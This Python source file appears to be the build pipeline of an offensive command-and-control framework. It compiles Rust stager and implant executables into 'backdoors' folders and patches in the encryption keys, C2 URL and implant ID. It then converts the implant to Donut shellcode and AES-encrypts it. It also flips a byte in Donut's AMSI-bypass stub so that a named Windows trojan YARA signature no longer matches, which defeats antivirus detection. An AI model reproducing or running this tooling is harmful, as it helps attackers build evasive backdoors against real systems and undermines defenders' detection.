# bab/build.py — cargo compilation, binary patching, donut conversion

import os
import shutil
import subprocess
from pathlib import Path

from .ui       import section, ok, err, info
from .config   import HERE, ROOT, BUILD_DIR, IMPLANT_OUT
from .assemble import assemble_implant, assemble_stager
from .loader   import thornldr_implant, rebuild_stub

# ── Implant config patcher ────────────────────────────────────────────────────────
_MAGIC   = b'THORNCFG'
_KEY_LEN = 32
_IV_LEN  = 16
_URL_LEN = 256
_IMP_LEN = 64

def _patch_binary(data: bytes, key: bytes, iv: bytes, url: bytes, imp_id: bytes) -> bytes:
    idx = data.find(_MAGIC)
    if idx == -1:
        raise ValueError("THORNCFG magic not found — make sure this is the right binary")
    buf = bytearray(data)
    pos = idx + len(_MAGIC)
    buf[pos:pos + _KEY_LEN] = key.ljust(_KEY_LEN, b'\x00');    pos += _KEY_LEN
    buf[pos:pos + _IV_LEN]  = iv.ljust(_IV_LEN,  b'\x00');     pos += _IV_LEN
    buf[pos:pos + _URL_LEN] = url.ljust(_URL_LEN, b'\x00');    pos += _URL_LEN
    buf[pos:pos + _IMP_LEN] = imp_id.ljust(_IMP_LEN, b'\x00')
    return bytes(buf)

# ── Cargo environment ─────────────────────────────────────────────────────────────
CARGO_TARGET = "x86_64-pc-windows-gnu"
_cargo_bin   = Path(os.environ.get("CARGO_HOME", Path.home() / ".cargo")) / "bin"
CARGO_ENV    = {**os.environ, "PATH": f"{_cargo_bin}:{os.environ.get('PATH', '')}"}

def _find_cargo() -> str:
    """Return path to cargo, searching common install locations."""
    # Already on PATH
    found = shutil.which("cargo")
    if found:
        return found
    # rustup default: ~/.cargo/bin/cargo
    candidate = _cargo_bin / ("cargo.exe" if os.name == "nt" else "cargo")
    if candidate.exists():
        return str(candidate)
    raise FileNotFoundError(
        "cargo not found.\n"
        "  Install Rust:  curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh\n"
        "  Then add to PATH or restart your terminal."
    )

_DONUT_DOCKER_IMAGE = "kalilinux/kali-rolling"

# ── Subprocess helper ─────────────────────────────────────────────────────────────
def run_cmd(args: list, cwd=None, env=None) -> bool:
    """Stream a subprocess, return True on success."""
    proc = subprocess.Popen(
        args, cwd=cwd, env=env or CARGO_ENV,
        stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True
    )
    for line in proc.stdout:
        print(f"    {line.rstrip()}")
    proc.wait()
    return proc.returncode == 0

# ── Build steps ───────────────────────────────────────────────────────────────────
def compile_cargo(label: str) -> bool:
    """Compile an already-assembled crate in BUILD_DIR/<label>/."""
    section(f"Build {label}")
    build_dir = BUILD_DIR / label

    if not build_dir.exists():
        err(f"Assembled crate not found at {build_dir} — assemble step must have failed.")
        return False

    # Wipe target dir if Cargo.toml was recently regenerated (avoids stale feature cache)
    target_dir = build_dir / "target"
    if target_dir.exists():
        shutil.rmtree(target_dir, ignore_errors=True)

    info("Running cargo build --release …")
    try:
        cargo = _find_cargo()
    except FileNotFoundError as e:
        err(str(e))
        return False
    if not run_cmd(
        [cargo, "build", "--release", f"--target={CARGO_TARGET}"],
        cwd=build_dir, env=CARGO_ENV
    ):
        err(f"{label} build failed.")
        return False

    exe = build_dir / "target" / CARGO_TARGET / "release" / f"{label}.exe"
    if not exe.exists():
        err(f"Expected binary not found: {exe}")
        return False

    if label == "stager":
        dest = ROOT / "backdoors" / "stagers" / "stager_release.exe"
        dest.parent.mkdir(parents=True, exist_ok=True)
    else:
        dest = BUILD_DIR / f"{label}_release.exe"

    shutil.copy2(exe, dest)
    ok(f"{dest.relative_to(ROOT) if dest.is_relative_to(ROOT) else dest}  ({dest.stat().st_size // 1024} KB)")
    return True

def patch_stager(cfg: dict) -> bool:
    section("Patch Stager Config")
    src = ROOT / "backdoors" / "stagers" / "stager_release.exe"
    if not src.exists():
        err("stager_release.exe not found — build stager first.")
        return False
    data  = src.read_bytes()
    magic = b'STAGERCFG'
    idx   = data.find(magic)
    if idx == -1:
        err("STAGERCFG magic not found in stager binary.")
        return False
    key = cfg["key"].encode().ljust(32, b'\x00')[:32]
    iv  = cfg["iv"].encode().ljust(16,  b'\x00')[:16]
    buf = bytearray(data)
    pos = idx + len(magic)
    buf[pos:pos + 32] = key;  pos += 32
    buf[pos:pos + 16] = iv
    src.write_bytes(bytes(buf))
    ok(f"Stager key/IV patched  ({src.stat().st_size // 1024} KB)")
    return True


def encrypt_shellcode_file(input_path: Path, output_path: Path, cfg: dict) -> bool:
    """AES-256-CBC encrypt a raw shellcode file using the build config key/IV."""
    section("Encrypt Shellcode")
    if not input_path.exists():
        err(f"Input file not found: {input_path}")
        return False
    try:
        from Crypto.Cipher import AES
        from Crypto.Util.Padding import pad as pkcs7_pad
    except ImportError:
        err("pycryptodome not installed.  Run: pip install pycryptodome")
        return False
    key = cfg["key"].encode().ljust(32, b'\x00')[:32]
    iv  = cfg["iv"].encode().ljust(16,  b'\x00')[:16]
    raw = patch_donut_bytes(input_path.read_bytes())
    enc = AES.new(key, AES.MODE_CBC, iv).encrypt(pkcs7_pad(raw, AES.block_size))
    output_path.parent.mkdir(parents=True, exist_ok=True)
    output_path.write_bytes(enc)
    ok(f"{output_path}  ({len(raw):,} bytes → {len(enc):,} bytes encrypted)")
    return True

def patch_implant(cfg: dict) -> bool:
    section("Patch Implant Config")
    src = BUILD_DIR / "implant_release.exe"
    tmp = BUILD_DIR / "implant_patched.exe"
    if not src.exists():
        err(f"implant_release.exe not found — build implant first.\n  (expected at {src})")
        return False
    try:
        patched = _patch_binary(
            src.read_bytes(),
            cfg["key"].encode(),
            cfg["iv"].encode(),
            cfg["url"].encode(),
            cfg["imp_id"].encode(),
        )
    except ValueError as e:
        err(str(e))
        return False
    tmp.write_bytes(patched)
    IMPLANT_OUT.mkdir(parents=True, exist_ok=True)
    dest = IMPLANT_OUT / "implant_patched.exe"
    shutil.copy2(tmp, dest)
    ok(f"backdoors/implant/implant_patched.exe  ({dest.stat().st_size // 1024} KB)")
    return True

# ── Donut stub YARA patch ─────────────────────────────────────────────────────────
# Windows_Trojan_Donutloader_f40e3759 — 18-byte sequence present in every Donut
# output that embeds the AMSI bypass patch.  Byte 0 is a length field (6 = write
# 6 bytes to AmsiScanBuffer).  Changing it to 7 causes Donut to write one extra
# harmless byte after the 'ret'; the YARA rule no longer matches.
_DONUT_YARA_SIG = bytes([
    0x06, 0xB8, 0x03, 0x40, 0x00, 0x80, 0xC3,
    0x4C, 0x8B, 0x49, 0x10, 0x49, 0x8B, 0x81,
    0x30, 0x08, 0x00, 0x00,
])

def patch_donut_bytes(data: bytes) -> bytes:
    """Return `data` with the Donut YARA stub signature neutralised (in-memory)."""
    buf = bytearray(data)
    sig = _DONUT_YARA_SIG
    for i in range(len(buf) - len(sig) + 1):
        if buf[i:i + len(sig)] == sig:
            buf[i] = 0x07     # length field: 6 → 7 (breaks YARA, harmless at runtime)
            return bytes(buf)
    return data               # signature not present — nothing to do

def _patch_donut_stub(path: Path) -> bool:
    original = path.read_bytes()
    patched  = patch_donut_bytes(original)
    if patched is original:
        info("Donut YARA signature not found in output — no patch needed")
        return True
    path.write_bytes(patched)
    sig_offset = original.find(_DONUT_YARA_SIG)
    ok(f"Donut stub patched at 0x{sig_offset:x}  (Windows_Trojan_Donutloader_f40e3759 neutralised)")
    return True


def _find_donut() -> str | None:
    """Return path to donut binary: tools/donut build > system PATH."""
    local = ROOT / "tools" / "donut" / "donut"
    if local.exists():
        return str(local)
    return shutil.which("donut")

def donut_implant() -> bool:
    section("Donut → shellcode")
    src = BUILD_DIR / "implant_patched.exe"
    if not src.exists():
        err(f"implant_patched.exe not found — patch implant first.\n  (expected at {src})")
        return False
    IMPLANT_OUT.mkdir(parents=True, exist_ok=True)
    out = IMPLANT_OUT / "beacon.bin"

    donut_bin = _find_donut()
    if donut_bin:
        if run_cmd([donut_bin, "-i", str(src), "-o", str(out), "-a", "2", "-e", "3", "-b", "1"]):
            ok(f"backdoors/implant/beacon.bin  ({out.stat().st_size // 1024} KB)")
            return _patch_donut_stub(out)
        err("donut binary failed.")
        return False

    if shutil.which("docker"):
        info(f"donut not found locally — using Docker ({_DONUT_DOCKER_IMAGE}) …")
        docker_cmd = (
            "apt-get update -qq && apt-get install -y -qq donut && "
            "donut -i /build/implant_patched.exe -o /work/backdoors/implant/beacon.bin -a 2 -e 3 -b 1"
        )
        if run_cmd([
            "docker", "run", "--rm",
            "-v", f"{BUILD_DIR}:/build",
            "-v", f"{ROOT}:/work",
            _DONUT_DOCKER_IMAGE,
            "sh", "-c", docker_cmd,
        ]):
            ok(f"backdoors/implant/beacon.bin  ({out.stat().st_size // 1024} KB)")
            return _patch_donut_stub(out)
        err("Docker donut run failed.")
        return False

    err("donut not available. Install donut or Docker — see README.")
    return False

# ── Compound build helpers ────────────────────────────────────────────────────────
def build_stager(cfg: dict) -> bool:
    if not assemble_stager():
        return False
    if compile_cargo("stager"):
        return patch_stager(cfg)
    return False

def build_implant(cfg: dict) -> bool:
    if not assemble_implant():
        return False
    if compile_cargo("implant"):
        if patch_implant(cfg):
            pe_path = BUILD_DIR / "implant_patched.exe"
            return thornldr_implant(pe_path)
    return False

def build_all(cfg: dict) -> bool:
    return build_stager(cfg) and build_implant(cfg)
